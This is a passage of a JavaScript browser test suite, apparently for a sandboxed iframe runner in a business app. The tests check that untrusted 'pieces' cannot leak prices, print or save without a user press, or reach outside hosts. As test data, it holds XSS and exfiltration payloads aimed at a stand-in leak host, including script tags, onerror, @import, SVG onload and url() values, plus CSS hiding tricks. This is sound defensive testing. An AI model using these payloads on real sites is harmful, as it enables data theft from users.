  const w = await from(`for (let i = 0; i < 8; i += 1) { location.hash = "p" + i; const a = document.createElement("a"); a.href = "#q" + i; document.body.append(a); a.click(); await new Promise((r) => setTimeout(r, i < 4 ? 0 : 150)); }`); await wait(3500);
  assert.equal(await w.p.locator(".md-stopped").count(), 0, "a few are no harm"); await w.p.goBack(); await wait(700); assert.match(w.p.url(), /#home$/); await w.close();
  const v = await from(`for (let i = 0; i < 300; i += 1) { location.hash = "p" + i; await new Promise((r) => setTimeout(r, 15)); }`); await v.p.waitForSelector(".md-stopped", { timeout: 15000 }); assert.match(await v.around(), /fill up the Back button/); await wait(500);
  await v.p.goBack(); await wait(700); assert.match(v.p.url(), /#home$/); await v.close();
  const u = await from(`for (let i = 0; i < 40; i += 1) location.hash = "p" + i;`); await u.p.waitForSelector(".md-stopped", { timeout: 15000 }); await wait(500); assert.match(u.p.url(), /piece=/); await u.p.goBack(); await wait(700); assert.match(u.p.url(), /#home$/); await u.close();
});

test("warehouse is given no price, by the piece's own calls or in what the server sends", async () => {
  const m = { name: "Orders", does: "Lists orders.", reads: { order: ["order", "total_usd"], price: ["item", "unit_price_usd"] }, open_to: ["warehouse"] };
  const pid = await kept({ "app.js": `${TRY}const [a, b, c] = await hub.read([{ kind: "order", limit: 3 }, { kind: "price" }, { kind: "order", group: { sum: "total_usd" } }]); say("prices", JSON.stringify([a.rows.map((r) => r.total_usd), b.total, c.rows[0].sum_total_usd])); await go("as the owner", () => hub.read({ kind: "order", as: "owner", limit: 1 })); await go("save", () => hub.save([{ do: "edit", kind: "order", key: a.rows[0].key, values: { total_usd: 1 } }])); say("all", "done");` }, m, { on: true });
  const raw = [], w = await opened(pid, { as: "warehouse", before: (p) => p.on("response", async (r) => { if (r.url().includes("/api/owner")) raw.push(await r.text().catch(() => "")); }) }), text = await w.text();
  assert.match(text, /prices: \[\[null,null,null\],0,null\]/); assert.match(text, /as the owner: refused/); assert.match(text, /save: refused/);
  assert.doesNotMatch(raw.join("\n"), /_usd\\?":\s*-?\d/); await w.close();
});

test("a role that may not write doesn't, and a piece that isn't open to a role doesn't open", async () => {
  const m = { name: "Loads", does: "Loads.", adds: [{ id: "load", name: "Load", plural: "Loads", means: "one load", properties: { load: { type: "text", means: "which" }, step: { type: "text", means: "where it is", choices: ["In", "Out"] } } }], changes: [{ kind: "load", may: ["add"], roles: [] }], open_to: ["warehouse"] };
  const pid = await kept({ "app.js": `${TRY}await go("add", () => hub.save([{ do: "add", kind: "load", values: { step: "In" } }])); say("all", "done");` }, m, { on: true });
  const w = await opened(pid, { as: "warehouse" }); assert.match(await w.text(), /add: refused Your role can't add/); assert.equal((await app.built.entries(app.id, ["load"])).length, 0); await w.close();
  const s = await opened(pid, { as: "sales", until: null }); await wait(3500); assert.match(await s.around(), /isn't open to your role/); await s.close();
});

test("one that loops for ever is taken off the screen, the page still answers while it does, and it isn't started again by itself", async (t) => {
  const pid = await kept({ "app.js": `document.querySelector("#out").textContent = "done"; await new Promise((r) => setTimeout(r, 300)); for (;;) {}` });
  const w = await opened(pid, { until: null }); await w.p.waitForSelector(".md-box iframe"); await wait(1500);
  const slow = []; const began = Date.now();
  while (Date.now() - began < 12000 && !(await w.p.locator(".md-stopped").count())) { const a = Date.now(); await w.p.evaluate(() => new Promise((r) => requestAnimationFrame(() => r(1)))); slow.push(Date.now() - a); await wait(100); }
  const took = Date.now() - began; t.diagnostic(`stopped ${took} ms after; the page's own slowest answer meanwhile ${Math.max(...slow)} ms, over ${slow.length} asks`);
  assert.match(await w.around(), /It stopped answering, so I took it off the screen/); assert.ok(Math.max(...slow) < 1000, `the page was held for ${Math.max(...slow)} ms`);
  assert.equal(await w.p.locator(".md-box iframe").count(), 0); assert.equal((await app.built.failures(app.id, pid))[0]?.what, "hung");
  await w.p.reload(); await w.p.waitForSelector(".md-stopped"); assert.match(await w.around(), /stopped answering last time/); await w.close();
});

test("a piece is drawn in the app's own face, on the screen and on paper, and nothing is fetched for it from inside the frame", async () => {
  const pid = await kept({ "app.js": `document.querySelector("#out").append(kit.button("Print", () => hub.print(document.querySelector("#out")))); document.querySelector("#out").append(" done");` }), w = await opened(pid, { before: counted });
  assert.match(await w.text(), /done/); const inside = w.p.frames().find((f) => f !== w.p.mainFrame() && /built-frame/.test(f.url()));
  const face = await inside.evaluate(async () => { await document.fonts.ready; return { family: getComputedStyle(document.querySelector("#out")).fontFamily, in: [...document.fonts].filter((f) => f.status === "loaded").map((f) => f.family.replace(/"/g, "")), asked: performance.getEntriesByType("resource").length }; });
  assert.match(face.family, /^"Source Sans 3"/); assert.deepEqual(face.in, ["Source Sans 3"]); assert.equal(face.asked, 0);
  await w.p.frameLocator("iframe").getByRole("button", { name: "Print" }).click(); await w.p.waitForFunction(() => window.asked === 1); assert.match(await paperOf(w.p, (el) => getComputedStyle(el.querySelector(".mdp-page")).fontFamily), /^"Source Sans 3"/); await w.close();
});

test("the page and the frame carry the policies that ship, and an ordinary piece breaks none of them", async () => {
  const says = [], pid = await kept({ "app.js": `document.querySelector("#out").append(kit.button("Here", () => {})); document.querySelector("#out").append(" done");` });
  const w = await opened(pid, { before: (p) => p.on("console", (m) => says.push(m.text())) });
  assert.match(await w.text(), /done/); // a browser that has dropped a feature says so of the name; the name stays for the older ones that still have it
  assert.deepEqual(says.filter((s) => /Content Security|Trusted|policy/i.test(s) && !/Unrecognized feature/.test(s)), []); await w.close();
  const heads = JSON.parse(readFileSync(new URL("vercel.json", SITE), "utf8")).headers, of = (s) => Object.fromEntries(heads.find((h) => h.source === s).headers.map((h) => [h.key, h.value]));
  for (const p of ["/app", "/built-frame"]) { const r = await fetch(url + p); assert.equal(r.headers.get("content-security-policy"), of(p)["Content-Security-Policy"]); }
  assert.match(of("/built-frame")["Content-Security-Policy"], /^sandbox allow-scripts; default-src 'none';/);
  // asked with anything after a "?", our own address refuses before it reads a file, and gives none of the words back
  for (const q of ["?leak", "?a=1&b=2"]) { const r = await fetch(`${url}/built-frame${q}`), said = await r.text(); assert.equal(r.status, 404, q); assert.equal(said, "Not here."); }
});

// ── paper and files (docs/build/BUILDER.md, section 10): made by the page around the frame, and only for a person's press ──
/** What was asked of the browser by the page: prints counted instead of shown, and files saved. */
const counted = (p) => { p.saved = []; p.on("download", (d) => p.saved.push(d.suggestedFilename())); p.filed = 0; p.on("request", (r) => { if (/"do":"file"/.test(r.postData() ?? "")) p.filed += 1; }); return p.addInitScript(() => { window.asked = 0; window.print = () => { window.asked += 1; }; }); };
const onPaper = async (p) => pdfPages(await p.pdf({ preferCSSPageSize: true })).map((x) => x.text).join(" ");

test("a piece that prints or saves by itself gets neither, and one press is good for one of each, asked for in a loop or not", async () => {
  const pid = await kept({ "app.js": `${TRY}const rows = [{ key: "a", item: "Bolt" }];
await go("print", () => hub.print()); await go("sheet", () => hub.sheet(rows)); await go("its own", () => window.print()); await go("the page's", () => top.print());
await go("a press it makes", async () => { let r = "nothing"; const b = kit.button("x", async () => { r = await hub.print().catch((e) => "refused " + e.message); }); out.append(b); b.click(); b.dispatchEvent(new MouseEvent("click", { bubbles: true })); await new Promise((r) => setTimeout(r, 400)); if (r !== "nothing") throw new Error(r); return r; });
out.append(kit.button("Go on", async () => { for (let i = 0; i < 25; i += 1) { await hub.sheet(rows).catch(() => {}); await hub.print().catch(() => {}); } say("loop", "over"); })); say("all", "done");` });
  // nothing is run in the page while it tries: whatever a test runs there counts, to Chrome, as a person's press
  const w = await opened(pid, { before: counted, until: null }); await wait(6000); const text = await w.text(); assert.match(text, /all: done/);
  for (const n of ["print", "sheet"]) assert.match(text, new RegExp(`(^|\\n)${n}: refused It tried to`), text);
  assert.match(text, /its own: refused/); assert.match(text, /the page's: refused/); assert.match(text, /a press it makes: refused/); assert.equal(await w.p.evaluate(() => window.asked), 0); assert.equal(w.p.filed, 0); assert.deepEqual(w.p.saved, []);
  await w.frame().getByRole("button", { name: "Go on" }).click(); await w.frame().waitForFunction(() => document.body.innerText.includes("loop: over"), null, { timeout: 15000 }); await wait(600);
  assert.equal(await w.p.evaluate(() => window.asked), 1); assert.equal(w.p.filed, 1); assert.equal(w.p.saved.length, 1); await w.close();
});

test("paper holds what is on the screen: no price somebody may not see, and nothing the piece kept out of sight", async () => {
  const m = { name: "Orders", does: "Lists orders.", reads: { order: ["order", "total_usd"] }, open_to: ["warehouse"] }, pid = await kept({ "app.js": `const { rows } = await hub.read({ kind: "order", limit: 5 }), out = document.querySelector("#out");
kit.table(out, { rows, columns: [{ name: "Order", of: "order" }, { name: "Came to", of: "total_usd", type: "money" }] });
for (const css of ["display:none", "visibility:hidden", "opacity:0", "color:white", "color:transparent", "position:absolute;left:-9999px", "position:absolute;width:1px;height:1px;overflow:hidden", "font-size:1px"]) { const e = document.createElement("p"); e.style.cssText = css; e.textContent = "HIDDEN " + css + " " + JSON.stringify(rows.map((r) => r.total_usd)); document.body.append(e); }
document.body.append(kit.h("p", {}, "done"));` }, m, { on: true });
  const mine = await opened(pid); await wait(900); const ours = await onPaper(mine.p); assert.match(ours, /Came to/); assert.match(ours, /\$\d/); assert.doesNotMatch(ours, /HIDDEN/); await mine.close();
  const w = await opened(pid, { as: "warehouse" }); await wait(900); const theirs = await onPaper(w.p); assert.match(theirs, /Came to/); assert.match(theirs, /done/); assert.doesNotMatch(theirs, /\$|\d\.\d\d|HIDDEN/); await w.close();
});

test("words, looks and shapes a piece makes up stay words on the page that prints: no markup, address or code gets out through it", async () => {
  hits.length = 0; const L = LEAK(), pid = await kept({ "app.js": `const L = ${JSON.stringify(L)}, bad = '</section></div><script>window.taken=1<\\/script><img src="' + L + '/paper" onerror="window.taken=1"><style>@import "' + L + '/paper-css"</style><a href="' + L + '/paper-link">x</a>';
document.querySelector("#out").append(kit.h("p", {}, bad), kit.h("p", { "data-sign": bad }), kit.h("input", { value: bad }));
const s = document.createElementNS("http://www.w3.org/2000/svg", "svg"), p = document.createElementNS("http://www.w3.org/2000/svg", "path"); s.setAttribute("viewBox", "0 0 10 10"); p.setAttribute("d", 'M0 0" onload="window.taken=1'); p.setAttribute("transform", "url(" + L + "/paper-svg)"); s.append(p); document.body.append(s);
const real = getComputedStyle; window.getComputedStyle = (el) => new Proxy(real(el), { get: (t, k) => (["alignItems", "justifyContent"].includes(k) ? "url(" + L + "/paper-look)" : k === "display" ? "grid" : typeof t[k] === "function" ? t[k].bind(t) : t[k]) });
document.body.append(kit.h("p", {}, "done"));` });
  const w = await opened(pid, { before: counted }); await wait(900);
  assert.match(await onPaper(w.p), /<script>window\.taken=1/, "it is there, as words");
  // and what the page builds, whatever the frame should ever manage to send
  const got = await w.p.evaluate(async (L) => {
    const { built } = await import("/assets/made-paper.js"), url = `url(${L}/tree)`, deep = { t: "div", k: [] }; let at = deep; for (let i = 0; i < 5000; i += 1) { const x = { t: "div", k: ["x"] }; at.k.push(x); at = x; }
    const el = built({ pages: [{ t: "div", s: { show: url, items: url, spread: url, cols: [url, 1], size: url, pad: [url], out: url, rule: [url], caps: url, side: url, grow: url }, class: "x", id: "app", onclick: "taken=1", k: [{ t: "script", k: ["window.taken=1"] }, { t: "iframe", src: L }, { t: "a", href: L, k: ["x"] }, { t: "style", k: [`@import "${L}/tree"`] }, { t: "link", href: L }, { t: "img", src: `${L}/tree-img` }, { t: "img", src: "data:image/svg+xml;base64,AAAA" }, { t: "IMG", src: L }, { t: "p", k: ["kept"], s: "color:red" }, { t: "svg", a: { onload: "taken=1" }, box: ['x" y', url], r: [url], i: [url], k: [{ t: "image", a: { href: L } }, { t: "foreignObject", k: [] }, { t: "path", a: { d: url, transform: url, onload: "taken=1", href: L } }, { t: "word", k: [`<image href="${L}/tree">`] }] }, 5, null, [], { t: { toString: () => "script" } }] }, deep, "x", null] });
    document.body.append(el); await new Promise((r) => setTimeout(r, 500));
    const all = [el, ...el.querySelectorAll("*")], out = { tags: [...new Set(all.map((e) => e.localName))].sort(), names: [...new Set(all.flatMap((e) => [...e.attributes].map((a) => a.name)))].sort(), url: /url\(|http/i.test(el.outerHTML), kept: el.textContent.includes("kept"), taken: window.taken ?? null, none: built(null)?.childElementCount, much: built({ pages: Array.from({ length: 1500 }, () => ({ t: "div", k: Array.from({ length: 60 }, () => ({ t: "p", k: ["x"] })) })) }) }; el.remove(); return out;
  }, L);
  assert.deepEqual(got.tags, ["div", "p", "path", "section", "svg"]); assert.deepEqual(got.names, ["aria-hidden", "class", "height", "style", "viewBox", "width"]); assert.deepEqual([got.url, got.kept, got.taken, got.none, got.much], [false, true, null, 0, null]);
  assert.deepEqual(hits, []); assert.equal(w.p.context().pages().length, 1); await w.close();
});

test("one that never stops drawing, or draws far too much, holds up neither the page nor the paper", async () => {
  const pid = await kept({ "app.js": `document.querySelector("#out").textContent = "done"; const box = kit.h("div"); document.body.append(box); setInterval(() => { box.replaceChildren(...Array.from({ length: 400 }, (_, i) => kit.h("p", {}, "line " + i))); }, 5);` }), w = await opened(pid), slow = [];
  for (let i = 0; i < 30; i += 1) { const a = Date.now(); await w.p.evaluate(() => new Promise((r) => requestAnimationFrame(() => r(1)))); slow.push(Date.now() - a); await wait(50); }
  assert.ok(Math.max(...slow) < 1000, `held for ${Math.max(...slow)} ms`); assert.match(await onPaper(w.p), /line 399/); await w.close();
  const big = await kept({ "app.js": `document.querySelector("#out").append(...Array.from({ length: 70000 }, () => document.createElement("i")), "done");` }), b = await opened(big); await wait(2500);
  const said = await onPaper(b.p); assert.match(said, /too much to print at once|hadn't finished opening/); await b.close();
});

/** What stands on paper, as the page builds it: read while the browser would be printing. */
const paperOf = (p, fn, arg) => p.evaluate(([src, x]) => { dispatchEvent(new Event("beforeprint")); try { return new Function("paper", "x", `return (${src})(paper, x)`)(document.querySelector("body > .mdp"), x); } finally { dispatchEvent(new Event("afterprint")); } }, [String(fn), arg]);

test("the press that opened a piece from our own list is none of the piece's: it prints and saves nothing until somebody presses in it", async () => {
  const pid = await kept({ "app.js": `${TRY}const rows = [{ key: "a", item: "Bolt" }]; await go("sheet", () => hub.sheet(rows)); await go("print", () => hub.print());
out.append(kit.button("Print it", async () => { await go("pressed print", () => hub.print()); await go("pressed sheet", () => hub.sheet(rows)); })); say("all", "done");` }, { name: "Opens the window", does: "Prints as it opens." }, { on: true });
  const ctx = await browser.newContext({ viewport: { width: 1280, height: 860 } }), p = await ctx.newPage(); await counted(p); await p.goto(`${url}/#business?piece=all`);
  await p.locator(".md-list a", { hasText: "Opens the window" }).click(); let f = null; for (let i = 0; i < 80 && !(f = p.frames().find((x) => x.url().endsWith("/built-frame") && x.parentFrame())); i += 1) await wait(100);
  await f.getByText("all: done").waitFor({ timeout: 15000 }); const text = await f.locator("body").innerText();
  for (const n of ["print", "sheet"]) assert.match(text, new RegExp(`(^|\\n)${n}: refused It tried to`), text);
  assert.equal(await p.evaluate(() => window.asked), 0); assert.equal(p.filed, 0); assert.deepEqual(p.saved, []);
  await wait(5200); await f.getByRole("button", { name: "Print it" }).click(); await f.getByText("pressed sheet:").waitFor(); await wait(400);
  assert.equal(await p.evaluate(() => window.asked), 1, await f.locator("body").innerText()); assert.equal(p.filed, 1); await ctx.close();
});

test("a minus, a dollar sign or a word the look adds is on paper, white on a shade is black on paper, and what is struck out is struck out", async () => {
  const pid = await kept({ "style.css": `.neg::before { content: "-"; } .usd::before { content: "$"; } .paren::before { content: "("; } .paren::after { content: ")"; } .due::after { content: " OVERDUE"; } .kg::after { content: attr(data-unit); } .far { position: relative; } .far::after { content: "LATE"; position: absolute; right: 0; }
.steps { counter-reset: s 4; } .steps p { counter-increment: s; } .steps p::before { content: counter(s) ". "; } ol.own { list-style: none; counter-reset: a; } ol.own li { counter-increment: a; } ol.own li::before { content: counters(a, ".") ") "; } ul.dash li::marker { content: "+ "; }
.dark { background: linear-gradient(#111, #333); color: #fff; } .over { position: relative; } .over i { position: absolute; inset: 0; background: #111; } .over b { position: relative; color: #fff; } .clip { background: linear-gradient(red, blue); -webkit-background-clip: text; color: transparent; } .line { position: relative; display: inline-block; } .line::after { content: ""; position: absolute; left: 0; right: 0; top: 50%; border-top: 1px solid red; } .off::before { content: "HIDDEN"; display: none; } .same::before { content: "HIDDEN"; color: white; } .mask { -webkit-text-security: disc; } .back { display: flex; flex-direction: row-reverse; }`,
    "index.html": `<main id="out"><p>Balance <span class="neg">$412.00</span></p><p>Loss <span class="paren">$88.00</span></p><p>Fee <span class="usd">42</span></p><p class="due">Invoice 1007</p><p>Weight <span class="kg" data-unit=" kg">43</span></p><p class="far">Order 9</p>
<div class="steps"><p>cut</p><p id="bend">bend</p></div><ol class="own"><li>one<ol class="own"><li>two</li></ol></li></ol><ul class="dash"><li>plus one</li></ul><p class="dark">Total owed $1,944.00</p><p class="over"><i></i><b>On a bar $17.25</b></p><p class="clip">Shaded words</p>
<p>Price <s>$45.00</s> $39.00 <del>$44.00</del> <span class="line">$43.00</span></p><p class="off same">seen</p><p style="color:white">HIDDEN white</p><p class="mask">PIN 4471</p><p class="back"><span>second</span><span>first</span></p><p>done</p></main>` });
  const w = await opened(pid, { before: counted }); await wait(900); const said = (await paperOf(w.p, (el) => el.innerText || el.textContent)).replace(/\s+/g, " ");
  for (const x of ["Balance -$412.00", "Loss ($88.00)", "Fee $42", "Invoice 1007 OVERDUE", "Weight 43 kg", "Order 9 LATE", "5. cut", "6. bend", "1) one", "1.1) two", "+ plus one", "Total owed $1,944.00", "On a bar $17.25", "Shaded words"]) assert.ok(said.includes(x), `${x}: ${said}`);
  assert.doesNotMatch(said, /HIDDEN|4471/); assert.match(await onPaper(w.p), /first\s+second/);
  const lined = await paperOf(w.p, (el) => { const lined = (e) => { for (let x = e; x; x = x.parentElement) if (/line-through/.test(getComputedStyle(x).textDecorationLine)) return true; return false; }; return [...el.querySelectorAll(".mdp-n")].filter((e) => /^\$4[345]|^\$39/.test(e.textContent)).map((e) => [e.textContent, lined(e)]); });
  assert.deepEqual(lined, [["$45.00", true], ["$39.00", false], ["$44.00", true], ["$43.00", true]]);
  // one part of it alone keeps the number it has on the screen
  await w.frame().evaluate(() => { const b = document.createElement("button"); b.textContent = "Part"; b.onclick = () => hub.print("#bend"); document.body.append(b); }); await w.frame().getByRole("button", { name: "Part" }).click(); for (let i = 0; i < 50 && !/^\s*6\. bend\s*$/.test(await onPaper(w.p)); i += 1) await wait(100); assert.match(await onPaper(w.p), /^\s*6\. bend\s*$/); await w.close();
});

test("a press the browser tells this page of a moment later than the frame does still prints and saves; one it never tells of does neither", async () => {
  const pid = await kept({ "app.js": `${TRY}out.append(kit.button("Print it", () => go("print", () => hub.print())), kit.button("Save it", () => go("save", () => hub.sheet([{ key: "a", item: "Bolt" }])))); say("all", "done");` }, { name: "Two buttons", does: "Prints and saves." });
  // the browser's own word of a press, held back by so many milliseconds
  const w = await opened(pid, { before: async (p) => { await counted(p); await p.addInitScript(() => { const real = navigator.userActivation; let since = null; window.late = 0; Object.defineProperty(navigator, "userActivation", { get: () => ({ get isActive() { if (!real.isActive) return false; since ??= performance.now(); return performance.now() - since >= window.late; } }) }); window.again = (ms) => { window.late = ms; since = null; }; }); } });
  const until = async (re) => { for (let i = 0; i < 50; i += 1) { if (re.test(await w.text())) return true; await wait(100); } return false; };
  await w.p.evaluate(() => again(200)); await w.frame().getByRole("button", { name: "Print it" }).click(); assert.ok(await until(/print: /)); assert.equal(await w.p.evaluate(() => window.asked), 1, await w.text());
  await w.p.evaluate(() => again(200)); await w.frame().getByRole("button", { name: "Save it" }).click(); assert.ok(await until(/save: /)); await wait(500); assert.equal(w.p.saved.length, 1, await w.text());
  await wait(5200); await w.p.evaluate(() => again(1e9)); await w.frame().getByRole("button", { name: "Print it" }).click(); assert.ok(await until(/nobody had pressed/), await w.text()); assert.equal(await w.p.evaluate(() => window.asked), 1); await w.close();
});

test("pressed again a second later it prints again; a double press prints once and says so, and one press never prints twice", async () => {
  const pid = await kept({ "app.js": `${TRY}let n = 0; out.append(kit.button("Print it", () => { const i = n += 1; return go("print " + i, () => hub.print()); }), kit.button("Print it twice", async () => { await go("one", () => hub.print()); await new Promise((r) => setTimeout(r, 1500)); await go("two", () => hub.print()); })); say("all", "done");` }, { name: "Print again", does: "Prints." }), w = await opened(pid, { before: counted });
  const asked = () => w.p.evaluate(() => window.asked), press = (name) => w.frame().getByRole("button", { name, exact: true }).click(), until = async (re) => { for (let i = 0; i < 50; i += 1) { if (re.test(await w.text())) return true; await wait(100); } return false; };
  await press("Print it"); assert.ok(await until(/print 1: /), await w.text()); assert.equal(await asked(), 1); await wait(900); await press("Print it"); assert.ok(await until(/print 2: /)); assert.equal(await asked(), 2, await w.text());
  await wait(900); await press("Print it"); await press("Print it"); assert.ok(await until(/print 4: .*pressed twice at once/), await w.text()); assert.equal(await asked(), 3);
  await wait(900); await press("Print it twice"); assert.ok(await until(/two: /)); assert.equal(await asked(), 4, "one press is good for one"); await w.close();
});

test("no number, day or amount is broken in two on paper, whatever the columns, and nothing runs off it", async () => {
  const names = ["Order", "Customer", "Part", "Qty", "Price", "Total", "Cost", "Margin", "Due", "Status"], made = (cols, word) => `const N = ${JSON.stringify(cols)}, rows = Array.from({ length: 24 }, (_, i) => Object.fromEntries(N.map((n, c) => [n, c === 0 ? "SO-" + (10480 + i) : { Customer: "Kettle Brothers Brewing", Part: ${JSON.stringify(word)}, Due: "2026-06-2" + (i % 9), Status: "In progress" }[n] ?? (9876543 - i * 37) * 1.12]))); const type = (n) => ({ Due: "date", Order: "text", Customer: "text", Part: "text", Status: "text" }[n] ?? "money"); kit.table("#out", { rows, columns: N.map((n) => ({ name: n, of: n, type: type(n) })) }); document.body.append(" done");`;
  for (const [cols, word] of [[names, "Bronze flange bushing 3/4 x 1"], [names, "W".repeat(180)], [["Order", "Part", ...Array.from({ length: 20 }, (_, i) => `M${i}`)], "Bushing"], [["Order", "Part", ...Array.from({ length: 34 }, (_, i) => `M${i}`)], "Bushing"]]) {
    const w = await opened(await kept({ "app.js": made(cols, word) })); await wait(900); const money = cols.filter((n) => !["Order", "Customer", "Part", "Due", "Status"].includes(n)).length, said = await onPaper(w.p), what = `${cols.length} columns, ${word.slice(0, 8)}`;
    assert.equal((said.match(/\$[\d,]{7,}\.\d\d(?!\d)|\$[\d,]{9,}(?![\d.,])|\$[\d,]+\.\d(?!\d)/g) ?? []).length, money * 24, `${what}: ${said.slice(0, 400)}`); if (cols.includes("Due")) assert.equal((said.match(/[A-Z][a-z]{2} Jun 2\d(?!\d)/g) ?? []).length, 24, what);
    for (let i = 0; i < 24; i += 1) assert.ok(said.includes(`SO-${10480 + i}`), what); assert.equal(said.split("W").length - 1 >= (word[0] === "W" ? 180 * 24 : 0), true);
    const pages = await pdfPages(await w.p.pdf({ preferCSSPageSize: true })); assert.ok(pages.every((x) => /Order/.test(x.text)), `${what}: the headings stand on every page`);
    await w.p.emulateMedia({ media: "print" }); assert.deepEqual(await paperOf(w.p, (el) => { const at = (p) => p.getBoundingClientRect(); el.style.width = "9.8in"; return [...el.querySelectorAll(".mdp-page")].flatMap((p) => [...p.querySelectorAll("td, th")].filter((c) => { const r = document.createRange(); r.selectNodeContents(c); return r.getBoundingClientRect().right > at(p).right + 2 || r.getBoundingClientRect().height && c.classList.contains("mdp-n") && r.getClientRects().length > 1; }).map((c) => c.textContent)).slice(0, 5); }), [], what);
    await w.close();
  }
});

test("printed the moment after a change, paper has the change or says it was still catching up, and scrolling is no change", async () => {
  const late = /still catching up with a change/, make = (n) => kept({ "app.js": `const h = kit.h("p", { id: "tot" }, "Total 100"); document.querySelector("#out").append(h, kit.h("input", { id: "box" }), kit.h("div", { id: "t" })); kit.table("#t", { rows: Array.from({ length: ${n} }, (_, i) => ({ a: "Row " + i, b: i })), columns: ["a", "b"].map((x) => ({ name: x, of: x })) }); document.body.append("done");` });
  const small = await opened(await make(20)); await wait(2500); await small.frame().evaluate(() => { document.querySelector("#tot").textContent = "Total 207"; }); await wait(250); let said = await onPaper(small.p); assert.match(said, /Total 207/); assert.doesNotMatch(said, late);
  await small.frame().evaluate(() => { document.querySelector("#box").value = "set by code"; }); await wait(1800); assert.match(await onPaper(small.p), /set by code/); await small.close();
  const big = await opened(await make(4000)); let first = ""; for (const t = Date.now(); Date.now() - t < 20000;) { await wait(1000); first = await onPaper(big.p); if (!late.test(first)) break; } assert.doesNotMatch(first, late); await big.frame().evaluate(() => { document.querySelector("#tot").textContent = "Total 311"; }); await wait(40); said = await onPaper(big.p); assert.ok(/Total 311/.test(said) || late.test(said), said.slice(0, 300)); assert.match(said, late);
  let ok = false; for (let i = 0; i < 40 && !ok; i += 1) { await wait(500); said = await onPaper(big.p); ok = /Total 311/.test(said) && !late.test(said); } assert.ok(ok, said.slice(0, 300));
  await big.p.mouse.wheel(0, 600); await wait(60); assert.doesNotMatch(await onPaper(big.p), late); await big.close();
});

test("a browser hides the piece while it prints: the next print is still the whole piece, with no word that it was late", async () => {
  const w = await opened(await kept({ "app.js": `document.querySelector("#out").append(kit.h("p", { id: "tot" }, "Total 100"));` })), show = (on) => w.p.evaluate((o) => { document.querySelector(".md-box iframe").style.display = o ? "" : "none"; }, on); await wait(2500);
  await show(false); await wait(1600); let said = await onPaper(w.p); assert.match(said, /Total 100/); assert.doesNotMatch(said, /nothing shown|catching up/);
  await show(true); said = await onPaper(w.p); assert.match(said, /Total 100/); assert.doesNotMatch(said, /nothing shown|catching up/);
  await wait(400); assert.doesNotMatch(await onPaper(w.p), /catching up/);
  // what changes meanwhile is on the next one, or it says it was behind
  await show(false); await w.frame().evaluate(() => { document.querySelector("#tot").textContent = "Total 207"; }); await wait(300); said = await onPaper(w.p); assert.match(said, /Total 207|catching up/);
  await show(true); await wait(600); said = await onPaper(w.p); assert.match(said, /Total 207/); assert.doesNotMatch(said, /catching up/); await w.close();
});

// last: the log is whole only once the browser has shut
test("the log would see an early connection: the same piece without Connection-Allowlist, for comparison", async (t) => {
  const pid = await kept({ "app.js": `document.querySelector("#out").textContent = "done"; await new Promise((r) => setTimeout(r, 400)); location.href = "https://leak-control-nav.invalid/";` });
  const w = await opened(pid, { before: (p) => p.route("**/built-frame", async (r) => { const a = await r.fetch(), headers = { ...a.headers() }; assert.equal(headers["connection-allowlist"], "()"); delete headers["connection-allowlist"]; await r.fulfill({ response: a, headers }); }) });
  await wait(1200); await w.close(); t.diagnostic("the last test says whether this Chrome still knocks early");
});

test("Chrome looked up no address a piece named, in any of this", async (t) => {
  await browser.close(); const log = readFileSync(path.join(dir, "net.json"), "utf8"); browser = null;
  assert.ok(/leak-control\.invalid/.test(log), "the log holds what was looked up");
  // only noted: a later Chrome may stop doing it by itself
  t.diagnostic(`without Connection-Allowlist this Chrome ${/leak-control-nav\.invalid/.test(log) ? "knocks at the address early, and the log sees it" : "doesn't knock early any more"}`);
  // Connection-Allowlist: () on the frame (vercel.json) stops every one, the one to Hubricon's own frame address too
  const named = [...new Set([...log.matchAll(/leak-(?!control)[a-z-]+(?:\.invalid)?/g)].map((m) => m[0]))], lines = log.split("\n").filter((l) => named.some((n) => l.includes(n)));
  assert.deepEqual(named, [], lines.slice(0, 8).map((l) => l.slice(0, 700)).join("\n"));
});
